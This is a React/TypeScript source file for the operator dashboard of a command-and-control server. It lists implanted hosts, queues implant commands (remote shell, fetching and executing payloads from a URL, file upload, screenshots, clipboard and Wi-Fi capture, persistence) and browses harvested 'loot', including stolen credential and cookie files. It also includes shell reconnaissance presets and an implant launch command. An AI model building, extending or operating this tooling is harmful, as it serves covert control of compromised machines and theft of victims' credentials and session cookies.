import { useCallback, useEffect, useRef, useState } from "react";
import {
  Activity,
  ArrowDownToLine,
  Clock,
  Copy,
  Cpu,
  KeyRound,
  LayoutDashboard,
  LogOut,
  Monitor,
  RefreshCw,
  Search,
  Terminal,
  Trash2,
  Wifi,
  WifiOff,
  X,
} from "lucide-react";
import { api, AuthError, downloadLoot, setToken } from "./api";
import type { Agent, AgentDetail, Loot, Stats } from "./types";
import { formatAge, formatBytes, cn } from "./lib/utils";
import { Explorer } from "./components/explorer";
import { Overview } from "./components/overview";
import { TsvTable } from "./components/tsv-table";
import { Badge } from "./components/ui/badge";
import { Button } from "./components/ui/button";
import { Card, CardContent } from "./components/ui/card";
import { Dialog, DialogContent, DialogDescription, DialogHeader, DialogTitle } from "./components/ui/dialog";
import { Input } from "./components/ui/input";
import { ScrollArea } from "./components/ui/scroll-area";
import { Separator } from "./components/ui/separator";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "./components/ui/tabs";

const KINDS = [
  "shell",
  "fetch",
  "download",
  "exec",
  "upload",
  "ls",
  "screenshot",
  "clipboard",
  "wifi",
  "ps",
  "persist",
  "unpersist",
  "reharvest",
  "sleep",
  "exit",
] as const;

const argHint: Record<string, string> = {
  shell: "whoami /all",
  fetch: "https://host/file.txt",
  download: "https://host/file.exe C:\\Users\\Public\\file.exe",
  exec: "https://host/payload.exe",
  upload: "C:\\Users\\Public\\secret.txt",
  ls: "C:\\Users\\Public",
  screenshot: "no arguments",
  clipboard: "no arguments",
  wifi: "no arguments",
  ps: "no arguments",
  persist: "no arguments",
  unpersist: "no arguments",
  sleep: "30",
  reharvest: "no arguments",
  exit: "no arguments",
};

const statusTone: Record<string, string> = {
  ok: "border-emerald-500/40 bg-emerald-500/10 text-emerald-300",
  error: "border-red-500/40 bg-red-500/10 text-red-300",
  queued: "border-amber-500/40 bg-amber-500/10 text-amber-300",
  delivered: "border-sky-500/40 bg-sky-500/10 text-sky-300",
};

const SHELL_PRESETS = [
  "whoami /all",
  "ipconfig /all",
  "systeminfo",
  "tasklist /v",
  "net user",
  "net localgroup administrators",
  "arp -a",
  "route print",
  "dir C:\\Users",
];

export default function App() {
  const [token, setTokenState] = useState(() => localStorage.getItem("c2.token") ?? "");
  const [authOpen, setAuthOpen] = useState(!token);
  const [tokenDraft, setTokenDraft] = useState(token);

  const [agents, setAgents] = useState<Agent[]>([]);
  const [selected, setSelected] = useState<string | null>(null);
  const [detail, setDetail] = useState<AgentDetail | null>(null);
  const [filter, setFilter] = useState("");
  const [online, setOnline] = useState(false);
  const [view, setView] = useState<"overview" | "agents">("overview");
  const [stats, setStats] = useState<Stats | null>(null);

  const [toast, setToast] = useState("");
  const [preview, setPreview] = useState<{ loot: Loot; text: string } | null>(null);
  const [cmdKind, setCmdKind] = useState<string>("shell");
  const [cmdArgs, setCmdArgs] = useState("");

  const busy = useRef(false);
  const toastTimer = useRef<number | undefined>(undefined);

  const flash = useCallback((msg: string) => {
    setToast(msg);
    window.clearTimeout(toastTimer.current);
    toastTimer.current = window.setTimeout(() => setToast(""), 5000);
  }, []);

  useEffect(() => setToken(token), [token]);

  const refreshAgents = useCallback(async () => {
    if (!token || busy.current) return;
    busy.current = true;
    try {
      const res = await api.agents();
      setAgents(res.agents ?? []);
      setOnline(true);
    } catch (e) {
      if (e instanceof AuthError) setAuthOpen(true);
      else flash(String(e));
      setOnline(false);
    } finally {
      busy.current = false;
    }
  }, [token, flash]);

  useEffect(() => {
    void refreshAgents();
    const t = setInterval(() => void refreshAgents(), 4000);
    return () => clearInterval(t);
  }, [refreshAgents]);

  useEffect(() => {
    if (!token || view !== "overview") return;
    let alive = true;
    const tick = async () => {
      try {
        const s = await api.stats();
        if (alive) setStats(s);
      } catch (e) {
        if (e instanceof AuthError) setAuthOpen(true);
        else if (alive) flash(String(e));
      }
    };
    void tick();
    const t = setInterval(() => void tick(), 5000);
    return () => {
      alive = false;
      clearInterval(t);
    };
  }, [token, view, flash]);

  useEffect(() => {
    if (!selected) {
      setDetail(null);
      return;
    }
    let alive = true;
    const tick = async () => {
      try {
        const d = await api.agent(selected);
        if (alive) setDetail({ ...d, loot: d.loot ?? [], commands: d.commands ?? [] });
      } catch (e) {
        if (e instanceof AuthError) setAuthOpen(true);
        else if (alive) flash(String(e));
      }
    };
    void tick();
    const t = setInterval(() => void tick(), 3000);
    return () => {
      alive = false;
      clearInterval(t);
    };
  }, [selected, flash]);

  const saveToken = () => {
    const t = tokenDraft.trim();
    if (!t) return;
    localStorage.setItem("c2.token", t);
    setToken(t);
    setTokenState(t);
    setAuthOpen(false);
  };

  const logout = () => {
    localStorage.removeItem("c2.token");
    setToken("");
    setTokenState("");
    setTokenDraft("");
    setAgents([]);
    setDetail(null);
    setSelected(null);
    setStats(null);
    setPreview(null);
    setAuthOpen(true);
  };

  const refreshDetail = async (id: string) => {
    const d = await api.agent(id);
    setDetail({ ...d, loot: d.loot ?? [], commands: d.commands ?? [] });
  };

  const runCommand = async () => {
    if (!selected) return;
    if (cmdKind === "exit" && !confirm("Tell the implant to exit? It stops beaconing until restarted.")) return;
    try {
      await api.command(selected, cmdKind, cmdArgs);
      setCmdArgs("");
      flash(`${cmdKind} queued`);
      await refreshDetail(selected);
    } catch (e) {
      flash(String(e));
    }
  };

  const queueQuick = async (kind: string, args = "") => {
    if (!detail) return;
    try {
      await api.command(detail.id, kind, args);
      flash(`${kind} queued`);
      await refreshDetail(detail.id);
    } catch (e) {
      flash(String(e));
    }
  };

  const removeAgent = async (id: string) => {
    if (!confirm("Delete this agent and all its loot?")) return;
    try {
      await api.deleteAgent(id);
      if (selected === id) {
        setSelected(null);
        setView("overview");
      }
      flash("agent deleted");
      void refreshAgents();
    } catch (e) {
      flash(String(e));
    }
  };

  const openPreview = async (loot: Loot) => {
    try {
      setPreview(await api.loot(loot.id));
    } catch (e) {
      flash(String(e));
    }
  };

  const copyOutput = async (text: string) => {
    try {
      await navigator.clipboard.writeText(text);
      flash("output copied");
    } catch {
      flash("clipboard unavailable");
    }
  };

  const visible = agents
    .filter((a) => `${a.info.host} ${a.info.user} ${a.id} ${a.info.ips?.join(" ")}`.toLowerCase().includes(filter.toLowerCase()))
    .sort((a, b) => Number(b.online) - Number(a.online) || b.last_seen - a.last_seen);

  const onlineCount = agents.filter((a) => a.online).length;
  const credCount = detail?.loot.filter((l) => l.kind === "credentials").length ?? 0;
  const cookieCount = detail?.loot.filter((l) => l.kind === "cookies").length ?? 0;
  const previewIsTsv = preview
    ? preview.loot.path.toLowerCase().endsWith(".tsv") || (preview.text.split("\n", 1)[0] ?? "").includes("\t")
    : false;

  return (
    <div className="flex h-screen flex-col overflow-hidden">
      <header className="flex h-14 shrink-0 items-center gap-3 border-b px-4">
        <div className="flex items-center gap-2 font-mono text-sm font-semibold tracking-tight">
          <Terminal className="size-4 text-primary" />
          c2<span className="text-muted-foreground">/operators</span>
        </div>
        <div className="ml-3 flex items-center gap-1.5 rounded-full border px-2 py-0.5 text-[11px]">
          {online ? (
            <>
              <span className="size-1.5 animate-pulse rounded-full bg-primary" />
              <span className="text-muted-foreground">link stable</span>
            </>
          ) : (
            <>
              <WifiOff className="size-3 text-red-400" />
              <span className="text-red-400">no link</span>
            </>
          )}
        </div>
        <div className="ml-2 flex items-center gap-0.5 rounded-lg border p-0.5">
          <Button variant={view === "overview" ? "secondary" : "ghost"} size="sm" className="h-7 text-[11px]" onClick={() => setView("overview")}>
            <LayoutDashboard /> Overview
          </Button>
          <Button variant={view === "agents" ? "secondary" : "ghost"} size="sm" className="h-7 text-[11px]" onClick={() => setView("agents")}>
            <Monitor /> Hosts
          </Button>
        </div>
        <div className="ml-auto flex items-center gap-2">
          <Badge variant="secondary" className="font-mono">{onlineCount}/{agents.length} online</Badge>
          <Button variant="outline" size="sm" onClick={() => { setTokenDraft(token); setAuthOpen(true); }}>
            <KeyRound /> Token
          </Button>
          <Button variant="ghost" size="sm" onClick={logout}>
            <LogOut /> Logout
          </Button>
        </div>
      </header>

      <div className="flex min-h-0 flex-1">
        <aside className="flex w-64 shrink-0 flex-col border-r bg-card/30">
          <div className="flex items-center gap-1.5 p-3">
            <div className="relative flex-1">
              <Search className="absolute left-2 top-1/2 size-3.5 -translate-y-1/2 text-muted-foreground" />
              <Input
                value={filter}
                onChange={(e) => setFilter(e.target.value)}
                placeholder="filter hosts"
                className="h-8 pl-7 text-xs"
              />
            </div>
            <Button variant="ghost" size="icon" className="size-8 shrink-0" onClick={() => void refreshAgents()}>
              <RefreshCw />
            </Button>
          </div>
          <Separator />
          <ScrollArea className="min-h-0 flex-1">
            <div className="space-y-1 p-2">
              {visible.length === 0 && (
                <div className="space-y-1 p-3">
                  <p className="text-xs text-muted-foreground">No hosts.</p>
                  <p className="font-mono text-[10px] text-muted-foreground/70">
                    implant.exe -c2 https://host:8443 -token &lt;enroll&gt;
                  </p>
                </div>
              )}
              {visible.map((a) => (
                <button
                  key={a.id}
                  onClick={() => {
                    setSelected(a.id);
                    setView("agents");
                  }}
                  className={cn(
                    "w-full rounded-lg border p-2 text-left transition-colors",
                    selected === a.id ? "border-primary/60 bg-primary/10" : "border-transparent hover:bg-accent",
                  )}
                >
                  <div className="flex items-center gap-2">
                    <span className={cn("size-1.5 shrink-0 rounded-full", a.online ? "bg-primary" : "bg-muted-foreground/40")} />
                    <span className="truncate text-sm font-medium">{a.info.host}</span>
                    <span className="ml-auto shrink-0 font-mono text-[10px] text-muted-foreground">{formatAge(a.last_seen)}</span>
                  </div>
                  <div className="mt-0.5 flex items-center gap-2 pl-3.5 text-[11px] text-muted-foreground">
                    <span className="truncate">{a.info.user || "—"}</span>
                    <span className="ml-auto shrink-0 font-mono">{a.info.ips?.[0] ?? ""}</span>
                  </div>
                  <div className="mt-1 flex gap-1 pl-3.5">
                    <Badge variant="outline" className="px-1 py-0 text-[9px]">{a.loot} loot</Badge>
                    {a.pending > 0 && <Badge variant="outline" className="border-amber-500/40 px-1 py-0 text-[9px] text-amber-300">{a.pending} queued</Badge>}
                  </div>
                </button>
              ))}
            </div>
          </ScrollArea>
        </aside>

        <main className="min-w-0 flex-1 overflow-hidden">
          {view === "overview" ? (
            <Overview
              stats={stats}
              onSelectAgent={(id) => {
                setSelected(id);
                setView("agents");
              }}
            />
          ) : !detail ? (
            <div className="grid h-full place-items-center">
              <div className="text-center">
                <Terminal className="mx-auto size-6 text-muted-foreground/50" />
                <p className="mt-2 text-sm text-muted-foreground">select a host to browse loot</p>
              </div>
            </div>
          ) : (
            <div className="flex h-full flex-col p-4">
              <div className="flex items-start gap-3">
                <div className="grid size-10 shrink-0 place-items-center rounded-lg border bg-secondary font-mono text-sm font-semibold uppercase">
                  {detail.info.host.slice(0, 2)}
                </div>
                <div className="min-w-0">
                  <div className="flex items-center gap-2">
                    <h1 className="truncate text-lg font-semibold">{detail.info.host}</h1>
                    <Badge variant={detail.online ? "default" : "secondary"} className="shrink-0">
                      {detail.online ? "online" : "offline"}
                    </Badge>
                    <span className="font-mono text-[10px] text-muted-foreground">{detail.id}</span>
                  </div>
                  <p className="truncate font-mono text-xs text-muted-foreground">
                    {detail.info.domain ? `${detail.info.domain}\\` : ""}{detail.info.user} · {detail.info.os}/{detail.info.arch} · v{detail.info.version || "dev"} · seen {formatAge(detail.last_seen)} ago
                  </p>
                </div>
                <div className="ml-auto flex shrink-0 gap-2">
                  <Button size="sm" variant="outline" onClick={() => void queueQuick("reharvest")}>
                    <RefreshCw /> Reharvest
                  </Button>
                  <Button size="sm" variant="ghost" onClick={() => void removeAgent(detail.id)}>
                    <Trash2 />
                  </Button>
                </div>
              </div>

              <div className="mt-3 flex flex-wrap items-center gap-2 text-[11px] text-muted-foreground">
                <span className="flex items-center gap-1 rounded-md border px-1.5 py-0.5"><KeyRound className="size-3 text-emerald-400" />{credCount} credential files</span>
                <span className="flex items-center gap-1 rounded-md border px-1.5 py-0.5"><Activity className="size-3 text-amber-400" />{cookieCount} cookie files</span>
                <span className="flex items-center gap-1 rounded-md border px-1.5 py-0.5"><Clock className="size-3" />beacon {detail.info.interval}s</span>
                <span className="ml-auto font-mono">{formatBytes(detail.loot.reduce((n, l) => n + l.size, 0))} total</span>
              </div>

              <Tabs defaultValue="files" className="mt-3 flex min-h-0 flex-1 flex-col">
                <TabsList className="self-start">
                  <TabsTrigger value="files">Files</TabsTrigger>
                  <TabsTrigger value="console">Console</TabsTrigger>
                  <TabsTrigger value="info">Info</TabsTrigger>
                </TabsList>

                <TabsContent value="files" className="min-h-0 flex-1">
                  <Explorer key={detail.id} loot={detail.loot} onPreview={(l) => void openPreview(l)} onDownload={(l) => void downloadLoot(l)} />
                </TabsContent>

                <TabsContent value="console" className="min-h-0 flex-1">
                  <div className="flex h-full flex-col gap-3">
                    <div className="rounded-xl border bg-card p-3">
                      <div className="flex flex-wrap gap-1.5">
                        {KINDS.map((k) => (
                          <Button
                            key={k}
                            size="sm"
                            variant={cmdKind === k ? "default" : "outline"}
                            className="h-7 font-mono text-[11px]"
                            onClick={() => setCmdKind(k)}
                          >
                            {k}
                          </Button>
                        ))}
                      </div>
                      {cmdKind === "shell" && (
                        <div className="mt-2 flex flex-wrap gap-1">
                          {SHELL_PRESETS.map((preset) => (
                            <button
                              key={preset}
                              type="button"
                              onClick={() => setCmdArgs(preset)}
                              className="rounded border px-1.5 py-0.5 font-mono text-[10px] text-muted-foreground hover:bg-accent hover:text-foreground"
                            >
                              {preset}
                            </button>
                          ))}
                        </div>
                      )}
                      <div className="mt-2 flex gap-2">
                        <Input
                          value={cmdArgs}
                          onChange={(e) => setCmdArgs(e.target.value)}
                          onKeyDown={(e) => e.key === "Enter" && void runCommand()}
                          className="font-mono text-xs"
                          placeholder={argHint[cmdKind]}
                        />
                        <Button onClick={() => void runCommand()} disabled={!detail.online}>Run</Button>
                      </div>
                      <p className="mt-1.5 text-[10px] text-muted-foreground">
                        Delivered on next beacon; retried up to 3× until a result is posted. Shell runs via cmd.exe, 90s timeout.
                      </p>
                    </div>
                    <ScrollArea className="min-h-0 flex-1 rounded-xl border bg-card">
                      <div className="space-y-2 p-3">
                        {detail.commands.length === 0 && <p className="text-xs text-muted-foreground">no commands issued</p>}
                        {[...detail.commands].reverse().map((c) => (
                          <div key={c.id} className="rounded-md border bg-background/40 p-2">
                            <div className="flex items-center gap-2 text-xs">
                              <span className="font-mono text-muted-foreground">#{c.id}</span>
                              <Badge variant="outline" className="font-mono">{c.kind}</Badge>
                              <span className="truncate font-mono text-muted-foreground">{c.args || "—"}</span>
                              {typeof c.exit_code === "number" && c.exit_code !== 0 && (
                                <Badge variant="outline" className="border-red-500/40 text-red-300">exit {c.exit_code}</Badge>
                              )}
                              {c.attempts && c.attempts > 1 && (
                                <span className="font-mono text-[10px] text-muted-foreground">attempt {c.attempts}</span>
                              )}
                              <span className="ml-auto shrink-0 font-mono text-[10px] text-muted-foreground">
                                {new Date(c.ts * 1000).toLocaleTimeString()}
                              </span>
                              <Badge variant="outline" className={cn(statusTone[c.status])}>{c.status}</Badge>
                            </div>
                            {c.output && (
                              <div className="relative mt-1.5">
                                <Button
                                  variant="ghost"
                                  size="icon"
                                  className="absolute right-1 top-1 size-6 text-muted-foreground"
                                  title="Copy output"
                                  onClick={() => void copyOutput(c.output)}
                                >
                                  <Copy className="size-3" />
                                </Button>
                                <pre className="max-h-56 overflow-auto whitespace-pre-wrap break-all rounded bg-black/40 p-2 pr-8 font-mono text-[11px] text-zinc-300">
                                  {c.output}
                                </pre>
                              </div>
                            )}
                          </div>
                        ))}
                      </div>
                    </ScrollArea>
                  </div>
                </TabsContent>

                <TabsContent value="info" className="min-h-0 flex-1 overflow-auto">
                  <div className="grid gap-3 sm:grid-cols-2 lg:grid-cols-4">
                    <InfoCard icon={<Cpu />} label="os" value={`${detail.info.os} ${detail.info.arch}`} />
                    <InfoCard icon={<Wifi />} label="addresses" value={detail.info.ips?.join(", ") || "none"} mono />
                    <InfoCard icon={<Activity />} label="beacon" value={`${detail.info.interval}s`} />
                    <InfoCard icon={<Clock />} label="first seen" value={new Date(detail.first_seen * 1000).toLocaleString()} />
                    <InfoCard icon={<Cpu />} label="version" value={detail.info.version || "dev"} mono />
                    <InfoCard icon={<Wifi />} label="domain" value={detail.info.domain || "—"} mono />
                  </div>
                </TabsContent>
              </Tabs>
            </div>
          )}
        </main>
      </div>

      {toast && (
        <div className="fixed bottom-4 right-4 z-50 flex items-center gap-2 rounded-lg border bg-card px-3 py-2 text-xs shadow-lg">
          <span className="font-mono">{toast}</span>
          <button className="text-muted-foreground hover:text-foreground" onClick={() => setToast("")}><X className="size-3" /></button>
        </div>
      )}

      <Dialog open={authOpen} onOpenChange={(o) => token && setAuthOpen(o)}>
        <DialogContent className="max-w-md">
          <DialogHeader>
            <DialogTitle>Operator token</DialogTitle>
            <DialogDescription>Printed by the server at startup as "operator token". Stored in localStorage.</DialogDescription>
          </DialogHeader>
          <form className="flex gap-2" onSubmit={(e) => { e.preventDefault(); saveToken(); }}>
            <Input value={tokenDraft} onChange={(e) => setTokenDraft(e.target.value)} placeholder="adm_…" autoFocus />
            <Button type="submit">Save</Button>
          </form>
        </DialogContent>
      </Dialog>

      <Dialog open={!!preview} onOpenChange={(o) => !o && setPreview(null)}>
        <DialogContent className={cn("max-h-[82vh]", previewIsTsv ? "max-w-5xl" : "max-w-3xl")}>
          <DialogHeader>
            <DialogTitle className="truncate font-mono text-sm">{preview?.loot.path}</DialogTitle>
            <DialogDescription className="font-mono">
              {preview && `${preview.loot.kind} · ${formatBytes(preview.loot.size)} · ${preview.loot.sha256.slice(0, 16)}`}
            </DialogDescription>
          </DialogHeader>
          {preview && (
            <>
              {preview.text ? (
                previewIsTsv ? (
                  <TsvTable text={preview.text} onFlash={flash} />
                ) : (
                  <pre className="max-h-[54vh] overflow-auto rounded-md border bg-background/60 p-3 font-mono text-[11px] leading-relaxed">
                    {preview.text}
                  </pre>
                )
              ) : (
                <p className="rounded-md border border-dashed p-6 text-center text-xs text-muted-foreground">binary or large file — use download</p>
              )}
              <div className="flex justify-end">
                <Button size="sm" onClick={() => void downloadLoot(preview.loot)}>
                  <ArrowDownToLine /> Download
                </Button>
              </div>
            </>
          )}
        </DialogContent>
      </Dialog>
    </div>
  );
}

function InfoCard({ icon, label, value, mono }: { icon: React.ReactNode; label: string; value: string; mono?: boolean }) {
  return (
    <Card>
      <CardContent className="p-3">
        <div className="flex items-center gap-1.5 text-[10px] uppercase tracking-wide text-muted-foreground">
          <span className="[&_svg]:size-3">{icon}</span>
          {label}
        </div>
        <p className={cn("mt-1 truncate text-xs", mono && "font-mono")}>{value}</p>
      </CardContent>
    </Card>
  );
}
